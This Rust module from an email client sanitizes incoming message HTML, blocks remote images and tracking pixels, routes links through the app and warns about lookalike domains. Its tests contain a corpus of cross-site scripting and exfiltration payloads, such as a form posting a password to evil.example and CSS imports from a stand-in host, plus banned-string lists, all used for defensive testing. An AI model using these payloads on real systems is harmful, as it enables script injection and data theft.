//! Turning a message body into a page that is safe to show: sanitized HTML, links
//! routed through the shell, remote content blocked unless the sender is trusted.
//! The page is served under [`csp`] into an iframe with `sandbox=""`.

use std::borrow::Cow;
use std::collections::HashSet;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex, PoisonError};

use percent_encoding::{NON_ALPHANUMERIC, percent_decode_str, utf8_percent_encode};
use url::Url;

/// The scheme the app serves rendered messages and link clicks under.
pub const MESSAGE_SCHEME: &str = "dockpost-message";

/// How the webview spells the scheme's origin: Windows and Android serve custom
/// schemes over `http://<scheme>.localhost`.
pub fn message_origin() -> String {
    if cfg!(any(windows, target_os = "android")) {
        format!("http://{MESSAGE_SCHEME}.localhost")
    } else {
        format!("{MESSAGE_SCHEME}://localhost")
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Rendered {
    pub html: String,
    /// The message wanted remote images and did not get them.
    pub remote_blocked: bool,
    pub remote_allowed: bool,
}

/// The policy for the message rendered as `token`: inline styles and its own images only, plus
/// HTTPS images when the sender is trusted. No scripts, fonts, frames or forms. Its images are
/// below its token: a style must not reach `/link`, which would look like a click.
pub fn csp(token: &str, remote_allowed: bool) -> String {
    let origin = message_origin();
    let remote = if remote_allowed { " https:" } else { "" };
    format!(
        "default-src 'none'; style-src 'unsafe-inline'; img-src data: {origin}/{token}/{remote}; \
         base-uri 'none'; form-action 'none'; sandbox"
    )
}

/// What stands above a printed message.
// ponytail: on one page with it, so the message's own styles reach the head too; a frame once that is abused.
pub(crate) struct Head<'a> {
    pub(crate) title: &'a str,
    pub(crate) lines: &'a [String],
}

impl Head<'_> {
    fn html(&self) -> String {
        let lines: String = (self.lines.iter())
            .map(|line| format!("<div>{}</div>", ammonia::clean_text(line)))
            .collect();
        format!(
            "<header style=\"margin-bottom:16px;padding-bottom:12px;border-bottom:1px solid #999\">\
             <h1 style=\"margin:0 0 8px;font-size:18px\">{}</h1>{lines}</header>",
            ammonia::clean_text(self.title)
        )
    }
}

/// The page for a body: its HTML if it has any, else its text. Images inside the message load
/// from below `token`, under their content ID. `head` goes above it, for printing.
pub(crate) fn message(
    token: &str,
    head: Option<&Head<'_>>,
    html: Option<&str>,
    text: Option<&str>,
    remote_allowed: bool,
    dark: bool,
) -> Rendered {
    let blocked = Arc::new(AtomicBool::new(false));
    let content = match (html, text) {
        (Some(html), _) => sanitize(html, token, remote_allowed, &blocked, &Arc::default()),
        (None, Some(text)) => format!(
            "<pre style=\"white-space: pre-wrap; font: inherit\">{}</pre>",
            ammonia::clean_text(text)
        ),
        (None, None) => String::new(),
    };
    // A message with colours of its own counts on a white page.
    let dark = if dark && !sets_colors(&content) {
        DARK_STYLE
    } else {
        ""
    };
    Rendered {
        html: format!(
            "<!doctype html><html><head><meta charset=\"utf-8\"><style>{BASE_STYLE}{dark}</style>\
             </head><body>{}{content}</body></html>",
            head.map(Head::html).unwrap_or_default()
        ),
        remote_blocked: blocked.load(Ordering::Relaxed),
        remote_allowed,
    }
}

const BASE_STYLE: &str = "body{margin:16px;font:14px/1.5 system-ui,sans-serif;\
                          color:#1b1b1a;background:#fff;overflow-wrap:anywhere}\
                          img{max-width:100%;height:auto}";

/// The dark theme's colours, as in the shell's `tokens.css`.
const DARK_STYLE: &str = ":root{color-scheme:dark}body{color:#ecebe7;background:#1e1e1c}\
                          a{color:#8ab4f8}";

/// Whether HTML sets a colour or a background, in a style or as an attribute.
fn sets_colors(html: &str) -> bool {
    let html = html.to_ascii_lowercase();
    ["color", "background"].iter().any(|name| {
        html.match_indices(name).any(|(at, _)| {
            let rest = html[at + name.len()..]
                .trim_start_matches(|c: char| c == '-' || c.is_ascii_alphabetic());
            rest.trim_start().starts_with([':', '='])
        })
    })
}

/// The content IDs of the images inside the message that its HTML shows.
pub(crate) fn embedded(html: &str) -> HashSet<String> {
    // Most messages have none, and cleaning a long one takes a while.
    if !html.to_ascii_lowercase().contains("cid:") {
        return HashSet::new();
    }
    let shown = Arc::default();
    sanitize(html, "", false, &Arc::default(), &shown);
    std::mem::take(&mut *shown.lock().unwrap_or_else(PoisonError::into_inner))
}

/// The content ID in the last part of an image's URL, as [`message`] wrote it.
pub fn content_id(encoded: &str) -> Option<String> {
    let id = percent_decode_str(encoded).decode_utf8().ok()?;
    Some(id.into_owned())
}

/// Notes the content IDs of the images it shows in `shown`.
fn sanitize(
    html: &str,
    token: &str,
    remote_allowed: bool,
    blocked: &Arc<AtomicBool>,
    shown: &Arc<Mutex<HashSet<String>>>,
) -> String {
    let origin = message_origin();
    let images = format!("{origin}/{token}");
    let (blocked, shown) = (Arc::clone(blocked), Arc::clone(shown));
    ammonia::Builder::default()
        .add_tags(["font", "center", "style"])
        .rm_clean_content_tags(["style"])
        .add_clean_content_tags(["title"])
        .add_generic_attributes([
            "style",
            "class",
            "align",
            "valign",
            "width",
            "height",
            "bgcolor",
            "border",
            "cellpadding",
            "cellspacing",
            "color",
            "face",
            "size",
            "dir",
        ])
        .url_schemes(HashSet::from(["http", "https", "mailto", "data", "cid"]))
        .url_relative(ammonia::UrlRelative::Deny)
        .link_rel(Some("noopener noreferrer"))
        .attribute_filter(move |element, attribute, value| {
            match (element, attribute) {
                ("a", "href") => link(&origin, value).map(Cow::Owned),
                ("img", "src") => match scheme_cid(value).and_then(content_id) {
                    Some(id) => {
                        let src =
                            format!("{images}/{}", utf8_percent_encode(&id, NON_ALPHANUMERIC));
                        let mut shown = shown.lock().unwrap_or_else(PoisonError::into_inner);
                        shown.insert(id);
                        Some(Cow::Owned(src))
                    }
                    None => image(value, remote_allowed, &blocked),
                },
                // Remote sources hide in more places than `img src`; drop them all.
                (_, "srcset" | "background" | "poster" | "longdesc" | "cite" | "action") => None,
                _ => Some(Cow::Borrowed(value)),
            }
        })
        .clean(html)
        .to_string()
}

/// A message body the user wrote, cleaned for sending: formatting, lists, quotes and links
/// stay; scripts, styles, forms, frames and images, which could reach out, go.
pub(crate) fn outgoing(html: &str) -> String {
    ammonia::Builder::default()
        .rm_tags(["img"])
        .add_clean_content_tags(["title"])
        .url_schemes(HashSet::from(["http", "https", "mailto"]))
        .url_relative(ammonia::UrlRelative::Deny)
        .link_rel(Some("noopener noreferrer"))
        .clean(html)
        .to_string()
}

/// What a body says, without markup, for the search to compare words with.
pub(crate) fn words(html: Option<&str>, text: Option<&str>) -> String {
    let text = match html {
        // The cleaner escapes what stays; words next to a removed tag may run together,
        // which a search for parts of words does not mind.
        Some(html) => ammonia::Builder::empty()
            .add_clean_content_tags(["script", "style", "title"])
            .clean(html)
            .to_string()
            .replace("&nbsp;", " ")
            .replace("&lt;", "<")
            .replace("&gt;", ">")
            .replace("&amp;", "&"),
        None => text.unwrap_or_default().to_owned(),
    };
    text.split_whitespace().collect::<Vec<_>>().join(" ")
}

/// Routes a link through the shell, which shows its real target before opening it.
fn link(origin: &str, href: &str) -> Option<String> {
    let url = Url::parse(href).ok()?;
    matches!(url.scheme(), "http" | "https" | "mailto").then(|| {
        let to: String = url::form_urlencoded::byte_serialize(url.as_str().as_bytes()).collect();
        format!("{origin}/link?to={to}")
    })
}

/// What follows `cid:`, whose content ID is percent-encoded (RFC 2392).
fn scheme_cid(src: &str) -> Option<&str> {
    let (scheme, id) = src.trim().split_once(':')?;
    (scheme.eq_ignore_ascii_case("cid") && !id.is_empty()).then_some(id)
}

fn image<'v>(src: &'v str, remote_allowed: bool, blocked: &AtomicBool) -> Option<Cow<'v, str>> {
    let scheme = Url::parse(src).ok()?.scheme().to_owned();
    match scheme.as_str() {
        "data" if src.starts_with("data:image/") => Some(Cow::Borrowed(src)),
        "https" if remote_allowed => Some(Cow::Borrowed(src)),
        "http" | "https" => {
            blocked.store(true, Ordering::Relaxed);
            None
        }
        _ => None,
    }
}

/// A link the shell may open, with what to warn about before it does.
#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize)]
pub struct Link {
    pub url: String,
    /// The domain uses international letters, which can imitate another domain.
    pub lookalike: bool,
}

/// The target of a click on a rendered link, from the query of its `/link` URL.
pub fn clicked(query: &str) -> Option<Link> {
    let (_, to) = url::form_urlencoded::parse(query.as_bytes()).find(|(key, _)| key == "to")?;
    openable(&to)
}

/// `url` if it is a web or mail address, the only kinds the shell hands to the OS.
pub fn openable(url: &str) -> Option<Link> {
    let url = Url::parse(url).ok()?;
    matches!(url.scheme(), "http" | "https" | "mailto").then(|| Link {
        lookalike: is_lookalike(&url),
        url: url.into(),
    })
}

/// An internationalised domain, whose letters may imitate another (`xn--` labels, RFC 3492).
fn is_lookalike(target: &Url) -> bool {
    target
        .host_str()
        .is_some_and(|host| host.split('.').any(|label| label.starts_with("xn--")))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn the_words_of_a_body_are_what_it_shows() {
        let html = "<title>T</title><style>p{color:red}</style><p>Tom &amp; Ann&nbsp;met</p>\n\
                    <img alt=\"\" src=\"https://t.example/x\"><p>a &lt; b</p>";
        assert_eq!(words(Some(html), Some("ignored")), "Tom & Ann met a < b");
        assert_eq!(words(None, Some(" just\r\ntext ")), "just text");
        assert_eq!(words(None, None), "");
    }

    fn page(html: &str) -> Rendered {
        message("t0ken", None, Some(html), None, false, false)
    }

    /// A small corpus of hostile messages: each must render without running code,
    /// submitting anything or loading remote content.
    const HOSTILE: &[&str] = &[
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "<body onload=alert(1)>",
        "<a href=\"javascript:alert(1)\">click</a>",
        "<a href=\"JaVaScRiPt:alert(1)\">click</a>",
        "<iframe src=\"https://evil.example\"></iframe>",
        "<object data=\"https://evil.example/x.swf\"></object>",
        "<embed src=\"https://evil.example/x\">",
        "<form action=\"https://evil.example/steal\"><input name=password></form>",
        "<meta http-equiv=\"refresh\" content=\"0;url=https://evil.example\">",
        "<base href=\"https://evil.example/\">",
        "<link rel=stylesheet href=\"https://evil.example/x.css\">",
        "<svg><script>alert(1)</script></svg>",
        "<svg onload=alert(1)></svg>",
        "<math><mtext><img src=x onerror=alert(1)></mtext></math>",
        "<a href=\"data:text/html,<script>alert(1)</script>\">x</a>",
        "<img src=\"data:text/html;base64,PHNjcmlwdD4=\">",
        "<table background=\"https://evil.example/track.gif\"><tr><td>x</td></tr></table>",
        "<img srcset=\"https://evil.example/track.gif 1x\">",
        "<video poster=\"https://evil.example/p.jpg\"></video>",
        "<div style=\"background:url(https://evil.example/track.gif)\">x</div>",
        "<style>@import url(https://evil.example/x.css); body{background:url(//evil.example/t)}</style>",
        "<noscript><p title=\"</noscript><img src=x onerror=alert(1)>\"></noscript>",
    ];

    #[test]
    fn a_written_message_keeps_its_formatting_and_nothing_that_reaches_out() {
        let written = "<p><b>Bold</b> <i>italic</i></p><blockquote>quoted</blockquote><ul><li>one</li></ul>\
                       <a href=\"https://example.com\">link</a>";
        let cleaned = outgoing(written);
        for kept in [
            "<b>Bold</b>",
            "<i>italic</i>",
            "<blockquote>quoted</blockquote>",
            "<li>one</li>",
            "href=\"https://example.com\"",
        ] {
            assert!(cleaned.contains(kept), "lost {kept}: {cleaned}");
        }
        for input in HOSTILE {
            let html = outgoing(input).to_lowercase();
            for banned in [
                "<script",
                "onerror",
                "javascript:",
                "<iframe",
                "<form",
                "<img",
                "<style",
                "url(",
            ] {
                assert!(!html.contains(banned), "{input:?} kept {banned:?}: {html}");
            }
        }
    }

    #[test]
    fn hostile_messages_lose_every_way_to_run_code_or_submit() {
        for input in HOSTILE {
            let html = page(input).html.to_lowercase();
            for banned in [
                "<script",
                "onerror",
                "onload",
                "javascript:",
                "<iframe",
                "<object",
                "<embed",
                "<form",
                "<input",
                "<meta http",
                "<base",
                "<link",
                "data:text/html",
            ] {
                assert!(!html.contains(banned), "{input:?} kept {banned:?}: {html}");
            }
        }
    }

    #[test]
    fn remote_content_is_blocked_by_markup_and_by_policy() {
        for input in HOSTILE {
            let html = page(input).html;
            for attribute in ["src=\"https:", "srcset=", "background=\"", "poster="] {
                assert!(
                    !html.contains(attribute),
                    "{input:?} kept {attribute}: {html}"
                );
            }
        }
        // What markup cannot catch (CSS `url()`, `@import`) the policy refuses.
        let policy = csp("t0ken", false);
        assert!(policy.contains("default-src 'none'"));
        let images = format!("img-src data: {}/t0ken/;", message_origin());
        assert!(policy.contains(&images), "{policy}");
        assert!(!policy.contains("script-src"));
        assert!(!policy.contains("https:"));
    }

    #[test]
    fn a_tracking_pixel_is_dropped_and_reported() {
        let rendered = page("<p>Hi</p><img src=\"https://t.example/open.gif\" width=1 height=1>");

        assert!(rendered.remote_blocked);
        assert!(!rendered.html.contains("t.example"));
        assert!(rendered.html.contains("<p>Hi</p>"));
    }

    #[test]
    fn trusted_senders_get_their_https_images() {
        let rendered = message(
            "t0ken",
            None,
            Some("<img src=\"https://cdn.example/logo.png\">"),
            None,
            true,
            false,
        );

        assert!(!rendered.remote_blocked);
        assert!(rendered.html.contains("https://cdn.example/logo.png"));
        assert!(csp("t0ken", true).contains("/t0ken/ https:;"));
    }

    #[test]
    fn images_inside_the_message_load_below_its_token() {
        let html = "<img src=\"cid:logo+1%40example.com\"><img src=\"CID:b/../link?to=x\">";
        let rendered = page(html);

        let origin = message_origin();
        for path in ["logo%2B1%40example%2Ecom", "b%2F%2E%2E%2Flink%3Fto%3Dx"] {
            let src = format!("src=\"{origin}/t0ken/{path}\"");
            assert!(rendered.html.contains(&src), "{}", rendered.html);
        }
        assert!(!rendered.remote_blocked);
        let ids = ["logo+1@example.com", "b/../link?to=x"].map(str::to_owned);
        assert_eq!(embedded(html), HashSet::from(ids));
        assert!(embedded("<p>cid: is a word</p>").is_empty());
        let link = page("<a href=\"cid:logo\">x</a>").html;
        assert!(!link.contains("href"), "{link}");
    }

    #[test]
    fn links_go_through_the_shell() {
        let html = page("<a href=\"https://shop.example/a?b=c\">Shop</a>").html;

        let expected = format!(
            "href=\"{}/link?to=https%3A%2F%2Fshop.example%2Fa%3Fb%3Dc\"",
            message_origin()
        );
        assert!(html.contains(&expected), "{html}");
    }

    #[test]
    fn keeps_mail_layout() {
        let html = page(
            "<style>.x{color:red}</style><table width=\"600\" bgcolor=\"#fff\" \
             cellpadding=\"4\"><tr><td class=\"x\" style=\"padding:8px\" align=\"center\">\
             <font color=\"red\">Hi</font></td></tr></table>",
        )
        .html;

        for kept in [
            ".x{color:red}",
            "width=\"600\"",
            "bgcolor=\"#fff\"",
            "class=\"x\"",
            "style=\"padding:8px\"",
            "<font color=\"red\">",
        ] {
            assert!(html.contains(kept), "lost {kept}: {html}");
        }
    }

    #[test]
    fn shows_plain_text_as_text() {
        let html = message(
            "t0ken",
            None,
            None,
            Some("1 < 2 & <b>not bold</b>"),
            false,
            false,
        )
        .html;

        assert!(html.contains("&lt;b&gt;"), "{html}");
        assert!(!html.contains("<b>"), "{html}");
    }

    #[test]
    fn a_dark_page_is_only_for_messages_without_colors() {
        let dark = |html| {
            let page = message("t0ken", None, Some(html), None, false, true).html;
            page.contains(DARK_STYLE)
        };
        assert!(dark("<p>Which color? The background matters.</p>"));
        for own in [
            "<p style=\"COLOR : black\">x</p>",
            "<font color=red>x</font>",
            "<table bgcolor=\"#fff\"><tr><td>x</td></tr></table>",
            "<style>p{background-color:#fff}</style><p>x</p>",
        ] {
            assert!(!dark(own), "{own}");
        }
    }

    #[test]
    fn a_click_names_its_target_and_only_web_or_mail_targets_open() {
        let link = clicked("to=https%3A%2F%2Fshop.example%2Fa%3Fb%3Dc").unwrap();

        assert_eq!(link.url, "https://shop.example/a?b=c");
        assert!(!link.lookalike);
        assert!(clicked("to=javascript%3Aalert(1)").is_none());
        assert!(clicked("to=file%3A%2F%2F%2Fetc%2Fpasswd").is_none());
        assert!(clicked("other=x").is_none());
        assert!(openable("mailto:jane@example.com").is_some());
    }

    #[test]
    fn warns_about_internationalised_domains() {
        let lookalike = Url::parse("https://xn--pypal-4ve.com/login").unwrap();
        let plain = Url::parse("https://paypal.com/login").unwrap();

        assert!(is_lookalike(&lookalike));
        assert!(!is_lookalike(&plain));
    }
}
